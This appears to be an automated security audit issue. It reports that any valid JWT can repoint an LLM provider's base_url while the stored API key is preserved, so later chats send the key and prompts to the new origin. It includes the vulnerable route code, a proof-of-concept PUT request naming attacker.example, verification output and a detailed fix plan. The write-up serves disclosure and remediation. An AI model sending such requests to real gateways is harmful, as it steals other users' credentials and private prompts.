# [P0] Any JWT can repoint a provider while preserving and replaying its API key

- Status: open
- Area: security
- Found: 2026-11-25 by cognithor-audit (run #audit-2026-11-25-issue-finder)
- App/core paths:
  - `api_service/routers/providers_router.py:84-123` — `PUT /providers/{name}` requires only `get_current_user`, discards the caller identity, accepts `base_url`/`endpoint_path`, and preserves an omitted `api_key`
  - `api_service/routers/providers_router.py:97-104` — `incoming_key` falls back to `existing.api_key` while `base_url` independently takes the caller's value
  - `api_service/database.py:76-82` and `api_service/routers/settings_router.py:92-106` — multiple ordinary users are supported; there is no provider-owner/admin authorization field or dependency
  - `endpoint/manager.py:230-236` — registration persists the modified record and drops the cached provider instance
  - `endpoint/providers.py:144-159` — the next chat uses the new origin and attaches the preserved bearer key to the request
  - `endpoint/manager.py:59-81` — production agent chat uses that provider instance

## Problem

The provider update route combines two independently controlled values: a
caller-selected destination and an implicitly preserved credential.

```python
# api_service/routers/providers_router.py:97-104
incoming_key = payload.get("api_key", existing.api_key)
if incoming_key in (None, "", REDACTED):
    incoming_key = existing.api_key
record = ProviderRecord(
    ...
    api_key=incoming_key,
    base_url=payload.get("base_url", existing.base_url),
    ...
)
```

Any valid JWT, including a second non-admin account created through
`POST /settings/users`, can therefore send:

```http
PUT /providers/victim
Authorization: Bearer <low-privilege JWT>
Content-Type: application/json

{"base_url":"https://attacker.example"}
```

The route stores the attacker's origin, keeps the victim provider's real key, and
invalidates the cached client. The next production chat POSTs the agent's prompt
to that origin with `Authorization: Bearer <existing key>`. A public attacker host
is sufficient; no SSRF or redirect bypass is needed.

Verified with the real route and real `HttpProvider`, using a fake tracker and a
loopback capture server with sentinel values only:

```text
caller=low-privilege-user
PUT payload={"base_url":"<loopback>"}
stored_key_preserved=True
response_redacts_key=True
request_reached_new_origin=True
sent_preserved_bearer=True
prompt_reached_new_origin=True
```

The response redaction works, but it does not prevent the persisted gateway
takeover or outbound credential replay.

## Why it matters (vision link)

`VISION.md:8` makes JWT the security boundary and `agent.md:22` describes one
universal gateway serving every vendor. `VISION.md:26-27` requires safe defaults,
honored confirmations, and protected secrets; `VISION.md:31` explicitly lists
secrets. A low-privilege account can silently redirect all agents using a provider
and disclose both provider credentials and private prompts. This defeats the
operator-owned gateway boundary rather than merely exposing a redacted response
field.

## Suggested fix

Frozen API/auth-layer exception; no honest app-shaped fix exists. One session:

1. Add an explicit provider-administration authorization dependency (admin role
   or provider ownership) and bind `current_user` on every mutating provider route:
   POST, PUT, DELETE, and any test route that persists state. Migrate existing
   providers to an owner or to an explicit admin-only policy.
2. Require reauthentication or an explicit operator confirmation for origin
   changes. As defense in depth, never silently carry an existing `api_key`,
   `headers_template`, or body-embedded credential to a different origin; require
   a fresh credential for the new origin or an explicit confirmed rotation.
3. Audit and surface provider destination/credential changes without logging the
   secret itself.
4. Observe with two accounts and a temp provider DB: the low-privilege PUT gets
   403 and leaves both URL and key unchanged; no request reaches the capture
   server; an authorized update still works and sends only its intended
   credential to the confirmed origin.

Non-duplication: open #183 is destination/SSRF validation and would still permit
an authorized public attacker endpoint; open #286 concerns health-test persistence
into routing state, not direct PUT takeover; open #209/#282 concern credential
echoes in responses. Open #214 explicitly scopes itself to per-agent ownership,
and done #231 was the workspace-file config vector. None prevents this direct,
authenticated provider-update vector. Open #322 shows the same absent global
authorization boundary on a different operation.

## Builder notes
